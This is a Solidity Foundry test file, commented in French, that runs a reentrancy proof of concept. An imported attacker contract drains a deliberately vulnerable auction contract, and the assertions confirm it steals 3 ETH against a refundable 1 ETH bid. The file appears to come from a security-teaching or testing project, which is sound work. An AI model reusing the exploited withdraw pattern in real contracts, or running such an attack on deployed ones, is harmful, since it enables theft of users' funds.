// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {AdminAuction} from "../../../src/auction/vulnerable/AdminAuction.sol";
import {ReentrancyAttacker, IAdminAuction} from "../../../src/attackers/ReentrancyAttacker.sol";

contract ReentrancyTest is Test {
    AdminAuction auction;
    address seller = makeAddr("seller");
    address honest = makeAddr("honest");
    address attackerOwner = makeAddr("attackerOwner");

    function setUp() public {
        auction = new AdminAuction();
        vm.prank(seller);
        auction.createAuction("Tableau", 0, 1 days);
    }

    function test_Exploit_Reentrancy() public {
        // L'attaquant deploie son contrat et mise 1 ETH
        vm.deal(attackerOwner, 1 ether);
        vm.startPrank(attackerOwner);
        ReentrancyAttacker attacker = new ReentrancyAttacker(IAdminAuction(address(auction)));
        attacker.placeBid{value: 1 ether}(0);
        vm.stopPrank();

        // Un encherisseur honnete surencherit a 2 ETH : l'attaquant est credite de 1 ETH
        vm.deal(honest, 2 ether);
        vm.prank(honest);
        auction.bid{value: 2 ether}(0);

        // Le contrat detient 3 ETH, l'attaquant n'a droit qu'a 1 ETH
        assertEq(address(auction).balance, 3 ether);
        assertEq(auction.pendingReturns(address(attacker)), 1 ether);

        // Attaque : withdraw() est rappele en boucle
        vm.prank(attackerOwner);
        attacker.attack();

        // L'attaquant a vide le contrat : 3 ETH voles pour une mise remboursee de 1 ETH
        assertEq(address(attacker).balance, 3 ether);
        assertEq(address(auction).balance, 0);
        assertGt(attacker.reentryCount(), 0);
    }
}
